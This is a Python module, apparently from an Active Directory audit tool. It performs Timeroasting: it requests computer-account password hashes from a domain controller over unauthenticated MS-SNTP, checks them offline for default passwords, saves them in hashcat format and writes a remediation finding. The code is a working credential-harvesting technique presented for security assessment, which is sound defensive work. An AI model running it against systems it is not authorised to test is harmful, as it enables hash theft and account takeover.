"""Timeroasting: computer account password hashes over NTP, tested offline.

A DC answers an MS-SNTP request for any RID with an NTP response signed with
MD5(NT hash of that account's password || first 48 bytes of the response),
without any authentication (SecuraBV, "Timeroasting", 2023). NetExec's
timeroast module brute-forces RIDs; here the RIDs of the computer accounts
come from LDAP, so only real accounts are queried.

Each hash is then tested offline against the default password Windows gives a
computer account created as "pre-Windows 2000" or reset in ADUC: the lowercase
computer name without '$', at most 14 characters. That needs no logon
attempt, so it can't lock anything out. All hashes are saved in hashcat
format (mode 31300) for further offline cracking.

Machine-set passwords are random (120 characters) and can't be cracked; a
crackable hash means a default, manually set or weak password.
"""

import hashlib
import socket
import struct
import time
from binascii import hexlify, unhexlify
from pathlib import Path
from select import select
from typing import Dict, Iterable, Iterator, List, Tuple

from impacket.ntlm import compute_nthash

from ...utils.logger import get_logger
from ...utils.ldap import LDAPConnection
from ...utils.output import write_lines

# MS-SNTP client request using the MD5 authenticator; the RID and a dummy checksum are appended
NTP_PREFIX = unhexlify('db0011e9000000000001000000000000e1b8407debc7e50600000000000000000000000000000000e1b8428bffbfcd0a')
RATE = 50          # queries per second
GIVE_UP = 10       # seconds without any response before stopping


def default_password(sam: str) -> str:
    """Default pre-Windows 2000 / reset password: lowercase name without '$', max 14 chars."""
    return sam.rstrip('$').lower()[:14]


def sntp_hash(password: str, salt: bytes) -> bytes:
    return hashlib.md5(compute_nthash(password) + salt).digest()


def roast(dc: str, rids: Iterable[int], rate: int = RATE, give_up: int = GIVE_UP) -> Iterator[Tuple[int, bytes, bytes]]:
    """Yield (rid, md5 hash, salt) for the given RIDs. Unknown RIDs get no reply."""
    pending = list(rids)
    received = set()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.bind(('0.0.0.0', 0))
        interval = 1 / rate
        last_ok = time.time()
        index = 0
        while time.time() < last_ok + give_up:
            if index < len(pending):
                sock.sendto(NTP_PREFIX + struct.pack('<I', pending[index]) + b'\x00' * 16, (dc, 123))
                index += 1
            elif len(received) == len(pending):
                break
            ready, _, _ = select([sock], [], [], interval)
            if not ready:
                continue
            reply = sock.recvfrom(120)[0]
            if len(reply) != 68:
                continue
            rid = struct.unpack('<I', reply[-20:-16])[0]
            if rid in received:
                continue
            received.add(rid)
            last_ok = time.time()
            yield rid, reply[-16:], reply[:48]


class TimeroastChecker:
    """Requests computer account hashes over NTP and tests them for the default password."""

    def __init__(self, ldap_conn: LDAPConnection, output_paths: Dict[str, Path]):
        self.ldap = ldap_conn
        self.output_paths = output_paths
        self.logger = get_logger()
        self.base_dn = ldap_conn.config.base_dn

    def check_timeroast(self):
        self.logger.info("---Checking computer account passwords via Timeroasting (NTP)---")
        try:
            computers = self.ldap.query(
                self.base_dn,
                '(&(objectClass=computer)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))',
                ['sAMAccountName', 'objectSid', 'userAccountControl'])
        except Exception as e:
            self.logger.error(f"[-] Error enumerating computer accounts: {e}")
            return
        by_rid: Dict[int, str] = {}
        for c in computers:
            sid, sam = str(c.get('objectSid') or ''), c.get('sAMAccountName')
            if sid and sam and sid.rsplit('-', 1)[-1].isdigit():
                by_rid[int(sid.rsplit('-', 1)[-1])] = sam
        if not by_rid:
            self.logger.info("[*] No enabled computer accounts found")
            return

        dc = self.ldap.config.server
        self.logger.info(f"[*] Requesting NTP hashes for {len(by_rid)} computer account(s) from {dc} (UDP 123)")
        hashes: List[str] = []
        defaults: List[str] = []
        try:
            for rid, digest, salt in roast(dc, sorted(by_rid)):
                sam = by_rid.get(rid, str(rid))
                hashes.append(f"{sam}:$sntp-ms${hexlify(digest).decode()}${hexlify(salt).decode()}")
                if sntp_hash(default_password(sam), salt) == digest:
                    defaults.append(sam)
        except OSError as e:
            self.logger.error(f"[-] Timeroasting failed: {e}")
            return

        if not hashes:
            self.logger.warning(f"[!] No NTP responses from {dc} - UDP 123 filtered, or the DC doesn't serve "
                                "MS-SNTP; Timeroasting couldn't be tested")
            return
        self.logger.info(f"[*] Received {len(hashes)} of {len(by_rid)} hashes (saved to data, hashcat -m 31300 --username)")
        write_lines(hashes, self.output_paths['data'] / 'timeroast_hashes.txt')

        if defaults:
            self.logger.finding(f"{len(defaults)} computer account(s) use the default password "
                                "(lowercase computer name) - confirmed offline via Timeroasting")
            write_lines(sorted(defaults) + [
                "",
                "These computer accounts still have the default password Windows sets for accounts",
                "created as pre-Windows 2000 computers or reset in Active Directory Users and Computers:",
                "the lowercase computer name without '$' (at most 14 characters). Anyone can log on as",
                "these accounts. Confirmed offline from the NTP (Timeroasting) hash; no logon attempt",
                "was made.",
                "",
                "Recommendation: reset the passwords (or remove unused accounts), and restrict NTP",
                "(UDP 123) on the domain controllers to the networks that need it."],
                self.output_paths['findings'] / 'computers_default_password_timeroast.txt')
        else:
            self.logger.success("[+] No computer account uses the default password (checked offline via Timeroasting)")
